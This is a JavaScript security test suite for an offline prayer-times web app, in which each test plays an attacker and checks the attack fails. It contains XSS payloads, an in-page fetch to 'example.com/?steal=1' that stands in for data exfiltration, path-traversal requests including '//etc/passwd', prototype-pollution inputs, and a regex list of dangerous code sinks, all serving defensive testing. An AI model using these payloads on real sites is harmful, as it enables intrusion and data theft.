// Each test tries something an attacker would, and checks that it fails.
import assert from 'node:assert/strict';
import { appendFileSync, cpSync, mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { createServer, get } from 'node:http';
import { tmpdir } from 'node:os';
import { join, sep } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { start } from '../../server.mjs';
import { publicFile } from '../helpers.mjs';
import {
  DAMASCUS, newContext, open, server, stored, URL_,
} from './browser.mjs';

const PAYLOAD = '<img src=x onerror="window.pwned=1"><svg onload="window.pwned=1"><script>window.pwned=1</script>';
const clean = async (page) => {
  await page.waitForTimeout(200);
  assert.equal(await page.evaluate(() => window.pwned), undefined, 'injected code ran');
  assert.equal(await page.locator('main img, main script, dialog img, dialog script, header img').count(), 0);
};
const directives = (csp) => Object.fromEntries(csp.split(';').map((d) => d.trim().split(/\s+/)).filter(([n]) => n).map(([n, ...v]) => [n, v.join(' ')]));

test('every response carries strict security headers', async () => {
  for (const path of ['', 'js/app.js', 'sw.js', 'data/cities.json', 'missing']) {
    const { headers } = await fetch(URL_ + path);
    const csp = headers.get('content-security-policy');
    assert.doesNotMatch(csp, /unsafe-|\*|https?:|data:/);
    const d = directives(csp);
    assert.equal(d['default-src'], "'none'");
    assert.equal(d['script-src'], "'self'");
    assert.equal(d['connect-src'], "'self'");
    assert.equal(d['frame-ancestors'], "'none'");
    assert.equal(d['require-trusted-types-for'], "'script'");
    assert.equal(headers.get('x-content-type-options'), 'nosniff');
    assert.equal(headers.get('x-frame-options'), 'DENY');
    assert.equal(headers.get('referrer-policy'), 'no-referrer');
    assert.match(headers.get('strict-transport-security'), /max-age=\d{8}/);
    assert.match(headers.get('permissions-policy'), /camera=\(\).*microphone=\(\)/);
    assert.match(headers.get('permissions-policy'), /gyroscope=\(self\), magnetometer=\(self\)/, 'the compass, for this site alone');
  }
});

test('the page keeps the same policy on a host that cannot send headers', () => {
  const html = readFileSync(publicFile('index.html'), 'utf8');
  const meta = directives(html.match(/http-equiv="Content-Security-Policy" content="([^"]+)"/)[1]);
  const header = directives(readFileSync(publicFile('_headers'), 'utf8').match(/Content-Security-Policy: (.+)/)[1]);
  delete header['frame-ancestors']; // browsers accept this one only as a header
  assert.deepEqual(meta, header);
});

test('nothing is ever requested from another site', async () => {
  const context = await newContext({ geolocation: { latitude: 33.5138, longitude: 36.2765 }, permissions: ['geolocation'] });
  const requests = [];
  context.on('request', (r) => requests.push(r.url()));
  const page = await open({ context });
  await page.click('#open-places');
  await page.click('#locate');
  await page.waitForFunction(() => document.getElementById('place-name').textContent === 'دمشق');
  await page.click('#arm');
  await page.click('[data-sheet=voices-sheet]');
  await page.locator('#voices [data-play]').first().click();
  await page.waitForTimeout(500);
  assert.ok(requests.length > 10);
  for (const url of requests) {
    assert.ok(url.startsWith(URL_) || url.startsWith(`blob:${URL_}`), url);
    assert.doesNotMatch(url, /33\.5|36\.2|\?/, 'the position must never be in a request');
  }
  assert.deepEqual(await context.cookies(), []);
  await context.close();
});

test('markup in saved settings, the search box or a file name stays plain text', async () => {
  const page = await open({ settings: { place: { ...DAMASCUS, name: PAYLOAD.slice(0, 75) }, method: PAYLOAD, voice: { main: PAYLOAD } } });
  assert.match(await page.textContent('#place-name'), /<img src=x/);
  await clean(page);
  await page.click('#open-places');
  await page.fill('#city', PAYLOAD.slice(0, 60));
  await clean(page);
  await page.click('#close-places');
  await page.setInputFiles('#import', { name: `${PAYLOAD.replaceAll('/', '')}.mp3`, mimeType: 'text/html', buffer: readFileSync(publicFile('audio/tone.mp3')) });
  await page.waitForFunction(() => /أُضيف/.test(document.getElementById('import-status').textContent));
  await clean(page);
  assert.deepEqual(page.problems, []);
  await page.context().close();
});

test('corrupt or hostile storage never breaks the page', async () => {
  for (const raw of ['{', 'null', '[]', '{"place":{"lat":1e999}}', '{"__proto__":{"method":"x"},"method":"constructor"}', '"'.padEnd(200_000, 'x')]) {
    const context = await newContext({ serviceWorkers: 'block' });
    await context.addInitScript((value) => localStorage.setItem('miqat.settings', value), raw);
    const page = await open({ context });
    assert.equal(await page.textContent('#place-name'), 'مكة المكرمة', raw.slice(0, 40));
    assert.deepEqual(page.problems, []);
    await context.close();
  }
});

test('even code that gets into the page cannot load scripts, write markup or send data out', async () => {
  const page = await open({ settings: { place: DAMASCUS } });
  // Run the attempts from the page itself, where its policy applies.
  const results = await page.evaluate(async () => {
    const attempt = async (action) => {
      try {
        await action();
        return 'allowed';
      } catch {
        return 'blocked';
      }
    };
    const inline = document.createElement('script');
    const markup = await attempt(() => { document.body.innerHTML = '<b>x</b>'; });
    const policy = await attempt(() => trustedTypes.createPolicy('evil', { createHTML: (x) => x }));
    const again = await attempt(() => trustedTypes.createPolicy('miqat', { createScriptURL: (x) => x }));
    const text = await attempt(() => { inline.text = 'window.pwned = 1'; document.head.append(inline); });
    const remote = await attempt(() => { const s = document.createElement('script'); s.src = 'https://example.com/x.js'; });
    const send = await attempt(() => fetch('https://example.com/?steal=1', { mode: 'no-cors' }));
    const evaluate = await attempt(() => setTimeout('window.pwned = 1', 0));
    const image = await new Promise((resolve) => {
      const i = new Image();
      i.onload = () => resolve('allowed');
      i.onerror = () => resolve('blocked');
      i.src = 'https://example.com/pixel.png';
    });
    return { markup, policy, again, text, remote, send, evaluate, image };
  });
  for (const [name, outcome] of Object.entries(results)) assert.equal(outcome, 'blocked', name);
  await clean(page);
  await page.context().close();
});

test('another site cannot put the app in a frame', async () => {
  const evil = createServer((_, response) => response.setHeader('Content-Type', 'text/html').end(`<iframe src="${URL_}"></iframe>`));
  await new Promise((resolve) => { evil.listen(0, '127.0.0.1', resolve); });
  const context = await newContext({ serviceWorkers: 'block' });
  const page = await context.newPage();
  await page.goto(`http://127.0.0.1:${evil.address().port}/`);
  await page.waitForTimeout(500);
  const framed = await page.frames()[1].evaluate(() => Boolean(document.getElementById('place-name')));
  assert.equal(framed, false);
  await context.close();
  evil.close();
  evil.closeAllConnections();
});

test('a file changed after release is refused, not kept for offline use', async () => {
  const root = join(mkdtempSync(join(tmpdir(), 'miqat-')), sep);
  cpSync(fileURLToPath(publicFile('.')), root, { recursive: true });
  appendFileSync(join(root, 'js/format.js'), '\n// changed by someone else\n');
  const tampered = await start(0, root);
  const context = await newContext();
  const page = await open({ context, url: `http://localhost:${tampered.address().port}/` });
  const outcome = await page.evaluate(() => new Promise((resolve) => {
    navigator.serviceWorker.register(trustedTypes ? undefined : 'sw.js').catch(() => {});
    setTimeout(async () => {
      const registration = await navigator.serviceWorker.getRegistration();
      resolve(registration?.active ? 'installed' : 'refused');
    }, 3000);
  }));
  assert.equal(outcome, 'refused');
  await context.close();
  tampered.close();
  tampered.closeAllConnections();
  rmSync(root, { recursive: true });
});

test('the local server does not hand out files outside the app', async () => {
  const { port } = server.address();
  const status = (path) => new Promise((resolve) => { get({ host: '127.0.0.1', port, path }, (r) => { r.resume(); resolve(r.statusCode); }); });
  for (const path of ['/../package.json', '/..%2fpackage.json', '/%2e%2e/server.mjs', '/js/../../server.mjs', '/_headers', '/%00', '/%', '//etc/passwd', '/js']) {
    assert.equal(await status(path), 404, path);
  }
  assert.equal((await fetch(URL_, { method: 'POST' })).status, 405);
});

test('the source has none of the calls that turn text into code', () => {
  const root = fileURLToPath(publicFile('.'));
  const files = readdirSync(root, { recursive: true }).filter((f) => /\.(js|html|svg)$/.test(f) && !f.startsWith('vendor'));
  assert.ok(files.length > 12);
  for (const file of files) {
    const text = readFileSync(join(root, file), 'utf8');
    assert.doesNotMatch(text, /innerHTML|outerHTML|insertAdjacentHTML|document\.write|\beval\(|new Function|createContextualFragment|DOMParser|javascript:/, file);
    assert.doesNotMatch(text, /\son[a-z]+\s*=\s*["']|<script(?![^>]*\ssrc=)[^>]*>|\sstyle="/, file);
  }
});

test('settings keep nothing beyond the chosen place and preferences', async () => {
  const page = await open({ settings: { place: DAMASCUS } });
  await page.click('[data-sheet=settings-sheet]');
  await page.selectOption('#madhab', 'hanafi');
  const keys = Object.keys(await stored(page)).sort();
  assert.deepEqual(keys, ['adjust', 'alerts', 'digits', 'hour12', 'jumuah', 'keepAwake', 'lang', 'madhab', 'method', 'place', 'sound', 'voice', 'volume']);
  assert.equal(await page.evaluate(() => localStorage.length), 1);
  await page.context().close();
});
